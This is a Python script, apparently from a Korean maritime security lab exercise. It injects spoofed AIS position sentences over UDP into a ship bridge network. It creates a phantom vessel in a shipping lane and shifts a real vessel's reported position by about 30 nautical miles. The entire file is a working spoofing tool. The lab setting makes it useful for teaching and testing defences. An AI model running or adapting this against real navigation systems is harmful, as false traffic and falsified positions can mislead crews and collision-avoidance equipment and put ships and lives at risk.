#!/usr/bin/env python3
"""실습 14 2부: 브리지 LAN에 꽂힌 노트북(rogue)이 가짜 AIS 문장을 끼워 넣는다.
 (1) 존재하지 않는 선박(유령선) 하나를 항로 한가운데에 띄운다.
 (2) 실제 선박 440123001의 위치를 30해리 떨어진 곳으로 옮긴다.
사용: python3 ais_spoof.py [--to 10.70.0.20]"""
import argparse, socket, time
from pyais.encode import encode_dict
p = argparse.ArgumentParser(); p.add_argument("--to", default="10.70.0.20"); p.add_argument("--port", type=int, default=10110)
a = p.parse_args()
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
fakes = [{"type": 1, "mmsi": 440999066, "lat": 35.060, "lon": 129.130, "speed": 0.0, "course": 0.0, "status": 0},
         {"type": 1, "mmsi": 440123001, "lat": 35.550, "lon": 129.100, "speed": 12.0, "course": 45.0, "status": 0}]
for _ in range(3):
    for f in fakes:
        for line in encode_dict(f, radio_channel="A", talker_id="AIVDM"):
            s.sendto((line + "\r\n").encode(), (a.to, a.port))
    time.sleep(2)
print("[ch14] 유령선 440999066과 위치를 옮긴 440123001 문장을 3번씩 보냈습니다.")
